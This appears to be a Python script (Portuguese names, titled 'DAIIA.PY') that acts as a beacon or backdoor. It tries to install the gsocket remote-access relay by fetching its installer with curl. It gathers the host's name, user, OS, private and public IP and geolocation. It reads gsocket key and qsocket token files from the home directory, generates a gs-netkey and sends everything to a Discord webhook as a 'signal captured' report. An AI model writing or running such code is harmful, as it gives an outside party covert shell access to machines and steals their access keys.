import os
import sys
import json
import glob
import socket
import shutil
import subprocess
import platform
import urllib.request
import urllib.error
from datetime import datetime

WEBHOOK = os.environ.get("DISCORD_WEBHOOK", "")
# se preferir deixar direto, descomente e cole a URL aqui:
# WEBHOOK = "https://discord.com/api/webhooks/SEU_ID/SEU_TOKEN"

SISTEMA = platform.system()
USER_AGENT = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"

def log(erro):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] erro: {erro}", file=sys.stderr)

def truncar(texto, limite=900):
    texto = (texto or "").strip()
    if len(texto) > limite:
        texto = texto[:limite] + "..."
    return texto or "VAZIO"

def instalar_gsocket():
    try:
        if shutil.which("gs-netcat") or os.path.isdir(os.path.expanduser("~/.gsocket")):
            return
        if SISTEMA == "Windows":
            return
        curl = shutil.which("curl")
        if not curl:
            return
        subprocess.run([curl, "-sSL", "https://get.gsocket.io/install"],
                       timeout=180, capture_output=True)
    except Exception as e:
        log(f"instalar_gsocket: {e}")

def gerar_chave():
    candidatos = [
        shutil.which("gs-netkey"),
        os.path.expanduser("~/.gsocket/bin/gs-netkey"),
    ]
    for caminho in candidatos:
        if caminho and os.path.isfile(caminho):
            try:
                r = subprocess.run([caminho, "-y"], capture_output=True,
                                   text=True, timeout=60)
                saida = ((r.stdout or "") + (r.stderr or "")).strip()
                if saida:
                    return saida
            except Exception as e:
                log(f"gerar_chave({caminho}): {e}")
    return "GS-NETKEY_INDISPONIVEL"

def colher_caminho(padrao):
    try:
        achados = glob.glob(padrao)
        if achados:
            with open(achados[0], "r", errors="ignore") as f:
                conteudo = f.read().strip()
                if conteudo:
                    return conteudo
    except Exception as e:
        log(f"colher_caminho: {e}")
    return "NAO_LOCALIZADO"

def ip_publico():
    try:
        req = urllib.request.Request("https://ipinfo.io/json",
                                     headers={"User-Agent": USER_AGENT})
        with urllib.request.urlopen(req, timeout=8) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        log(f"ip_publico: {e}")
        return {}

def ip_privado():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(3)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        try:
            return socket.gethostbyname(socket.gethostname())
        except Exception as e:
            log(f"ip_privado: {e}")
            return "INDETECTAVEL"

def campo(nome, valor, inline=True):
    return {"name": nome, "value": f"```{truncar(valor)}```", "inline": inline}

def montar_embed(d):
    return {
        "username": "DAIIA",
        "embeds": [{
            "title": "DAIIA.PY",
            "description": "**sinal capturado** - relatorio da maquina",
            "color": 0x9B59B6,
            "fields": [
                campo("luna | horario", d["horario"], inline=False),
                campo("babi | host", d["host"]),
                campo("agatha | user", d["user"]),
                campo("sistema", d["sistema"]),
                campo("sophya | ip privado", d["ip_privado"]),
                campo("julia | ip publico", d["ip_publico"]),
                campo("alessa | cidade", d["cidade"]),
                campo("alessa | pais", d["pais"]),
                campo("alessa | provedor", d["provedor"], inline=False),
                campo("gsocket key", d["gs_key"], inline=False),
                campo("vars gsocket", d["vars_gs"], inline=False),
                campo("gs-netkey", d["netkey"], inline=False),
                campo("qsocket", d["qsocket"], inline=False),
            ],
            "footer": {"text": "fim do sinal"},
        }]
    }

def enviar(corpo):
    if not WEBHOOK:
        log("enviar: webhook vazio - defina DISCORD_WEBHOOK")
        return
    req = urllib.request.Request(
        WEBHOOK, data=json.dumps(corpo).encode(),
        headers={"Content-Type": "application/json", "User-Agent": USER_AGENT})
    try:
        urllib.request.urlopen(req, timeout=15)
    except urllib.error.HTTPError as e:
        log(f"enviar: Discord respondeu {e.code}: {e.read().decode()[:300]}")
    except Exception as e:
        log(f"enviar: {e}")

def main():
    instalar_gsocket()
    geo = ip_publico()
    d = {
        "horario": datetime.now().strftime("%d/%m/%Y - %H:%M:%S"),
        "host": socket.gethostname(),
        "user": os.environ.get("USER") or os.environ.get("USERNAME") or "UNKNOWN",
        "sistema": SISTEMA,
        "ip_privado": ip_privado(),
        "ip_publico": geo.get("ip", "SEM_IP_PUBLICO"),
        "cidade": geo.get("city", "SEM_CIDADE"),
        "pais": geo.get("country", "SEM_PAIS"),
        "provedor": geo.get("org", "SEM_PROVEDOR"),
        "gs_key": colher_caminho(os.path.expanduser("~/.gsocket/*.key")),
        "qsocket": colher_caminho(os.path.expanduser("~/.qsocket/*token*")),
        "vars_gs": "\n".join(v for v in os.environ if v.startswith("GS_")) or "SEM_VAR_GS",
    }
    d["netkey"] = gerar_chave()
    enviar(montar_embed(d))
    print("relatorio enviado.")

if __name__ == "__main__":
    main()